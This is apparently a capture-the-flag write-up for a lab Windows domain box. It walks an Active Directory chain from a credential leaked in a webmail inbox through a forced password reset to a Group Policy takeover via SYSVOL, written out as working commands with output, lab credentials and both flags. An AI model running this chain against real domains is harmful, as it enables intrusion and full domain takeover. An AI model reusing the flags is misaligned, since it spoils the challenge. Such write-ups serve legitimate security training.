## The box

oathvault is a medium Windows machine, a small domain with a webmail server on port 10000 and a domain controller behind it. The chain is a credential leak from an inbox, a delegated password reset, and a full GPO takeover through SYSVOL. This is the cleanest active directory attack path in the competition.

## Webmail and the first account

Usermin webmail on port 10000 takes domain accounts. The administrator account on the webmail box has a guessable password for the lab, and the inbox there contains the handover mail every admin writes before going on leave. It leaks the support account:

```bash
mira.owusu / Mira-Cache-2026!
```

![the handover mail leaking the support account credentials](images/oathvault/oathvault_webmail_inbox.png)

That account is in Remote Management Users, so WinRM works with it, and the handover share exposes the user flag:

```bash
$ nxc winrm 10.10.112.28 -u mira.owusu -p 'Mira-Cache-2026!'
WINRM 10.10.112.28 5985 DC01 [+] oathvault.ulfr\mira.owusu (Pwn3d!)
$ smbclient //10.10.112.28/handover -U mira.owusu -c 'get user.txt'
nestcon{user_4f1a8251849618ab}
```

## Helpdesk rights, resetting a service account's password

BloodHound from mira shows a single useful edge: mira is in Helpdesk, and Helpdesk holds User-Force-Change-Password on svc_policy. No interaction with the victim is needed, an ADSI DirectorySearcher lookup plus SetPassword does it directly:

```bash
$ nxc winrm 10.10.112.28 -u mira.owusu -p 'Mira-Cache-2026!' -X \
  "(New-Object DirectoryServices.DirectorySearcher('(sAMAccountName=svc_policy)')).FindOne() \
   .GetDirectoryEntry().Invoke('SetPassword','SvcPol-Wulf#2026!')"
```

## Policy Operators, GPO takeover

svc_policy is in Policy-Operators, and that group has GenericWrite on the GPO linked to the Domain Controllers OU. Editing a GPO through SYSVOL plus LDAP is the whole attack. ScheduledTasks.xml registers an ImmediateTaskV2 that runs as SYSTEM. The LDAP modify bumps the GPO version in gPTINI terms and registers the Scheduled Tasks client side extension in gPCMachineExtensionNames, so the DC actually processes the task on policy refresh. Then force the refresh as mira:

```bash
$ smbclient //10.10.112.28/SYSVOL -U svc_policy \
  -c 'cd oathvault.ulfr\Policies\{15ACD939-...}\Machine; put ScheduledTasks.xml; put GPT.INI'
$ ldapmodify -x -H ldap://10.10.112.28 -D svc_policy@oathvault.ulfr -w '...' -f mod.ldif
modifying entry "CN={15ACD939-...},CN=Policies,CN=System,DC=oathvault,DC=ulfr"
$ nxc winrm 10.10.112.28 -u mira.owusu -X 'gpupdate /force'
```

The task fires as SYSTEM on the DC and writes its output back into SYSVOL, which everyone can read:

```bash
$ smbclient //10.10.112.28/SYSVOL -U svc_policy -c 'cd ...\Machine; get out_flag1.txt'
nestcon{Root_f75eb6a5c4851355}
```

![the full GPO chain: password reset, SYSVOL plant, gpupdate, SYSTEM output](images/oathvault/oathvault_terminal.png)

Three details made this reliable: use an ImmediateTaskV2 with the {9756B581-76EC-4169-9AFC-0CA8D43ADB5F} clsid for the task element, keep %LocalTimeXmlEx% in the trigger boundaries so the CSE resolves the task to now, and bump GPT.INI version and the LDAP versionNumber together, or the DC decides nothing changed and skips your edit.
